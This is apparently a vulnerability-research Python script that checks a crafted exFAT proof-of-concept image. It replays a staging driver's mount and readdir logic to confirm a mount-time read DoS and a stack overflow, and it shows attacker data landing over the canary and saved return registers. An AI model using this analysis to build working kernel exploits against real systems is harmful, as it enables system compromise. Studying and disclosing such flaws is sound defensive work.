#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""verify_poc.py -- offline re-computation of what the staging exFAT 1.3.0
driver would do with an image, without booting a kernel.

It re-implements, line by line, the arithmetic of:

  1. exfat_fill_super / ffsMountVol / exfat_mount  -- is the volume accepted?
  2. load_alloc_bitmap / load_upcase_table         -- will mount hang or read 4 GiB?
  3. ffsReadDir -> exfat_get_uni_name_from_ext_entry
                                                   -- how far does the stack
                                                      write go?

Usage
    python verify_poc.py poc_readdir.img

Exit code 0 if the image is structurally valid and the overflow length was
computed, 1 if the volume would be rejected.
"""
import struct
import sys

SECTOR = 512
UNI_NAME_T = 516          # u16 name[256] + u16 name_hash + u8 name_len (+ pad)


def u16(b, o):
    return struct.unpack_from("<H", b, o)[0]


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def u64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def entry_type(buf, off):
    """Mimic exfat_get_entry_type()."""
    t = buf[off]
    if t == 0x00:
        return "UNUSED"
    if t & 0x80:
        return {0x05: "FILE", 0x04: "DIR", 0x40: "STREAM", 0x41: "EXTEND",
                0x01: "BITMAP", 0x02: "UPCASE"}.get(t & 0x7F, "CRITICAL")
    return "OTHER"


def main(path):
    data = open(path, "rb").read()
    print("file: %s  (%d bytes, %.1f MiB)" % (path, len(data), len(data) / 1048576.0))

    # ---- locate the volume: MBR partition or superfloppy ----
    if data[510:512] == b"\x55\xAA" and data[0:3] != b"\xEB\x76\x90":
        ptype = data[446 + 4]
        lba = u32(data, 446 + 8)
        cnt = u32(data, 446 + 12)
        print("MBR: partition1 type=0x%02X lba=%d sectors=%d" % (ptype, lba, cnt))
        vol_off = lba * SECTOR
    else:
        print("no MBR -> superfloppy (volume at sector 0)")
        vol_off = 0

    vol = data[vol_off:]
    print("\n=== 1. ffsMountVol / exfat_mount ===")
    print("PBR signature: %04X (need AA55)" % u16(vol, 510))
    bpb = 11
    nz = [i for i in range(53) if vol[bpb + i]]
    print("bpb[0..53) non-zero bytes: %s  (must be empty, else VFAT branch)"
          % ("none" if not nz else nz[:8]))

    vol_offset = u64(vol, bpb + 53)
    vol_length = u64(vol, bpb + 61)
    fat_offset = u32(vol, bpb + 69)
    fat_length = u32(vol, bpb + 73)
    clu_offset = u32(vol, bpb + 77)
    clu_count = u32(vol, bpb + 81)
    root_clu = u32(vol, bpb + 85)
    ver = u16(vol, bpb + 93)
    flags = u16(vol, bpb + 95)
    sec_bits = vol[bpb + 97]
    spc_bits = vol[bpb + 98]
    num_fats = vol[bpb + 99]

    cluster_size_bits = spc_bits + 9          # driver uses the 512-byte bdev sector
    cluster_size = 1 << cluster_size_bits
    dentries_per_clu = 1 << (cluster_size_bits - 5)
    num_clusters = clu_count + 2
    print("vol_length=%d sectors (%.1f MiB)  fat@%d len=%d  data@%d  clu_count=%d(->%d)  root=%d"
          % (vol_length, vol_length * SECTOR / 1048576.0, fat_offset, fat_length,
             clu_offset, clu_count, num_clusters, root_clu))
    print("fs_version=0x%04X vol_flags=0x%04X sector_bits=%d spc_bits=%d num_fats=%d"
          % (ver, flags, sec_bits, spc_bits, num_fats))
    print("=> cluster=%d B  entries/cluster=%d" % (cluster_size, dentries_per_clu))

    def cluster_off(clu):
        return (clu_offset + (clu - 2) * (cluster_size // SECTOR)) * SECTOR

    def fat_read(idx):
        return u32(vol, fat_offset * SECTOR + idx * 4)

    print("FAT[root=%d] = 0x%08X (EOF=0xFFFFFFFF)" % (root_clu, fat_read(root_clu)))

    # ---- load_alloc_bitmap / load_upcase_table ----
    print("\n=== 2. load_alloc_bitmap / load_upcase_table ===")
    map_entry = map_sectors = up_entry = up_sectors = None
    for i in range(dentries_per_clu):
        eo = cluster_off(root_clu) + i * 32
        t = entry_type(vol, eo)
        if t == "UNUSED":
            print("root[%d] = UNUSED, scan stops" % i)
            break
        if t == "BITMAP" and vol[eo + 1] == 0:
            map_clu = u32(vol, eo + 20)
            map_size = u64(vol, eo + 24) & 0xFFFFFFFF     # truncated to u32
            map_sectors = (((map_size - 1) & 0xFFFFFFFF) >> 9) + 1
            map_entry = i
        if t == "UPCASE":
            up_clu = u32(vol, eo + 20)
            tbl_size = u64(vol, eo + 24) & 0xFFFFFFFF     # truncated to u32
            up_sectors = (((tbl_size - 1) & 0xFFFFFFFF) >> 9) + 1
            up_entry = i
    if map_entry is None:
        print("[!] no allocation bitmap -> mount fails")
    else:
        print("bitmap entry@root[%d] clu=%d size_sectors=%d (kmalloc_array of %d pointers)"
              % (map_entry, map_clu, map_sectors, map_sectors))
    if up_entry is None:
        print("no upcase entry -> built-in table (normal)")
    else:
        cost = up_sectors * SECTOR / 1048576.0
        print("upcase entry@root[%d] clu=%d size_sectors=%d (would read %.1f MiB)"
              % (up_entry, up_clu, up_sectors, cost))
        if up_sectors > 1024:
            print("[!] abnormal upcase size -> mount reads %d sectors (%.0f MiB): a mount-time DoS"
                  % (up_sectors, cost))

    # ---- find the malicious file entry and replay the copy ----
    print("\n=== 3. ffsReadDir -> exfat_get_uni_name_from_ext_entry ===")
    file_idx = None
    for i in range(dentries_per_clu):
        eo = cluster_off(root_clu) + i * 32
        t = entry_type(vol, eo)
        if t in ("FILE", "DIR"):
            file_idx = i
            break
        if t == "UNUSED":
            break
    if file_idx is None:
        print("[!] no file entry found")
        return 1

    eo = cluster_off(root_clu) + file_idx * 32
    num_ext = vol[eo + 1]
    num_entries = (num_ext + 1) & 0xFF        # the driver stores this in a u8
    print("file entry @root[%d]: num_ext=%d -> num_entries(u8)=%d"
          % (file_idx, num_ext, num_entries))
    if num_entries == 0:
        print("[!] u8 truncation to 0: exfat_get_uni_name_from_ext_entry returns early")
        print("    (but the 24-byte entry_set still exists -- see the heap primitive)")
        return 0

    # get_entry_set_in_dir(ES_ALL_ENTRIES) validation
    ok = True
    for k in range(num_entries):
        eo2 = cluster_off(root_clu) + (file_idx + k) * 32
        t = entry_type(vol, eo2)
        if k == 0 and t not in ("FILE", "DIR"):
            ok = False
            print("  [x] entry 0 is %s, expected FILE/DIR" % t)
        elif k == 1 and t != "STREAM":
            ok = False
            print("  [x] entry 1 is %s, expected STREAM" % t)
        elif k >= 2 and t != "EXTEND":
            ok = False
            print("  [x] entry %d is %s, expected EXTEND" % (k, t))
            break
    if not ok:
        print("[!] entry_set validation failed -> get_entry_set_in_dir() returns NULL")
        return 1
    print("entry_set valid: 1 FILE + 1 STREAM + %d EXTEND" % (num_entries - 2))

    # Replay the copy: uniname advances by 15 u16 per iteration.
    max_off = -1
    for i in range(2, num_entries):
        base = (i - 2) * 15
        eo2 = cluster_off(root_clu) + (file_idx + i) * 32
        n = 0
        for k in range(15):
            ch = u16(vol, eo2 + 2 + k * 2)
            max_off = max(max_off, (base + k) * 2 + 1)
            n += 1
            if ch == 0:
                break
        if n == 15:                       # terminator written after a full entry
            max_off = max(max_off, (base + 15) * 2 + 1)

    print("iterations = num_entries-2 = %d" % (num_entries - 2))
    print("last byte offset = %d (0x%X)" % (max_off, max_off))
    print("caller buffer struct uni_name_t = %d bytes" % UNI_NAME_T)
    if max_off >= UNI_NAME_T:
        over = max_off + 1 - UNI_NAME_T
        print("==> overflow %d bytes (%.2f KiB) past uni_name, over the canary / saved x29,x30 / caller frame"
              % (over, over / 1024.0))
    else:
        print("==> no overflow")

    # Rebuild the written buffer to show that the spill content is attacker data.
    buf = bytearray(max_off + 2)
    for i in range(2, num_entries):
        base = (i - 2) * 15
        eo2 = cluster_off(root_clu) + (file_idx + i) * 32
        for k in range(15):
            ch = u16(vol, eo2 + 2 + k * 2)
            struct.pack_into("<H", buf, (base + k) * 2, ch)
            if ch == 0:
                break
        else:
            struct.pack_into("<H", buf, (base + 15) * 2, 0)
    print("\n[516..548) first bytes past the buffer (should be our fill pattern):")
    print("  " + buf[UNI_NAME_T:UNI_NAME_T + 32].hex(" "))
    print("[end-32..end):")
    print("  " + buf[max(0, max_off - 31):max_off + 1].hex(" "))
    return 0


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    sys.exit(main(sys.argv[1]))
